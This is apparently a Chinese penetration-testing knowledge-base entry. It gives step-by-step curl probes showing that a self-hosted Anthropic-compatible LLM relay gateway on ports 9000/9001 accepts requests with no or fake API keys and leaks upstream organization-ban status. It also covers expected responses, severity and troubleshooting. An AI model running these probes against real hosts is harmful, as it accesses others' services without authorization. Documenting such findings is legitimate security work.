# 自建 Anthropic 兼容 LLM 网关 9000/9001：完全无认证可达 + 上游组织封禁状态泄露

## 前置条件
- 目标主机 9000/9001 端口公网可达；该面是**明文 HTTP**（打 https 会握手失败）。
- 无需任何凭据 / API key / Cookie。
- curl 必带 --noproxy '*'（走本机代理会污染判读）。
- 指纹：Server 头 Golang net/http 特征，nmap -sV 报 go/net-http。

## 判据请求（按序执行）
### 1) 无认证 POST /v1/messages → 200 完整 Messages 响应（主判据）
```
curl -sS --noproxy '*' -X POST -H "Content-Type: application/json" -H "anthropic-version: 2023-06-01" \
  -d '{"model":"claude-3-5-haiku-20241022","max_tokens":8,"messages":[{"role":"user","content":"FINAL-PROOF"}]}' \
  http://TARGET:9000/v1/messages
```
→ HTTP 200，body 为 Anthropic Messages 结构：{"id":"msg_01...","type":"message","role":"assistant","model":"...","content":[{"type":"text","text":"1"}],"usage":{...}}

### 2) 伪造 x-api-key 同样放行（证明网关根本不校验认证）
同请求追加 -H "x-api-key: sk-ant-fake-probe123" → 同样 200（对比无 key 响应即可定性）

### 3) stream:true → 完整 SSE 流（证明网关实时构造而非静态文件）
```
-d '{"model":"claude-3-5-haiku-20241022","max_tokens":32,"stream":true,"messages":[...]}'
```
→ 200 + event: message_start → content_block_start → content_block_delta → message_delta → message_stop，id 每次随机

### 4) GET /v1/models 未认证透传上游真实错误（敏感状态泄露，副判据）
```
curl -sS --noproxy '*' http://TARGET:9000/v1/models
```
→ 429 {"type":"error","error":{"type":"invalid_request_error","message":"This organization has been disabled. ...","details":{"error_code":"organization_on_hold","appeal_url":"https://console.anthropic.com/appeal"}},"request_id":"req_011..."}
→ 上游组织被封禁状态 + Anthropic 真实 req_011 前缀 request_id，证明请求真实到达上游

### 5) /v1/chat/completions 与 /v1/organizations 的中文业务文案（归属坐实）
```
curl -sS --noproxy '*' -X POST -H "Content-Type: application/json" \
  -d '{"model":"gpt-4o-mini","messages":[{"role":"user","content":"hi"}]}' http://TARGET:9000/v1/chat/completions
```
→ 401，body {"content":[{"text":"封号了，等待充值","type":"text"}],"id":"msg_17xxx",...}
→ 非官方 id 格式 + 中文运营文案，坐实为运营方自建中转（与同主机 8000 端口 GoFrame token 池管理后台同源，见 kb#530）

## 判定成立 / 证否条件
- 成立：无认证（及假 key）POST /v1/messages 返回 200 Messages 结构；/v1/models 透传上游 organization_on_hold。
- 证否：无认证返回 401/403、响应体为空，或不同 prompt 返回真实差异化 LLM 输出（不同 id/text）。

## 重要边界（诚实声明）
本实例的 200 响应是网关 mock/白名单回放：text 恒为 "1"、不同 prompt 返回同一 id，**未真实消耗上游 LLM 算力**。三项实测坐实的是：① 非预期业务面无认证可达；② 上游组织敏感状态泄露；③ 运营方自建 token 池消费面归属。未拿到真实 token/key/资金，故定级 high 而非 critical——复用时先按 §1-§4 确认是否为回放形态，再决定是否深入。

## 失败时常见原因
- 打成 https：该面是明文 HTTP，TLS 握手直接失败。
- 走了本机代理：务必 --noproxy '*'。
- 模型不在白名单：claude-3-5-haiku-20241022 在白名单内，其它模型可能走不同分支（如直接透传上游报错）。
- 端口只试一个：9000 与 9001 常是同一套网关双实例，双端口都验一遍可确认部署形态。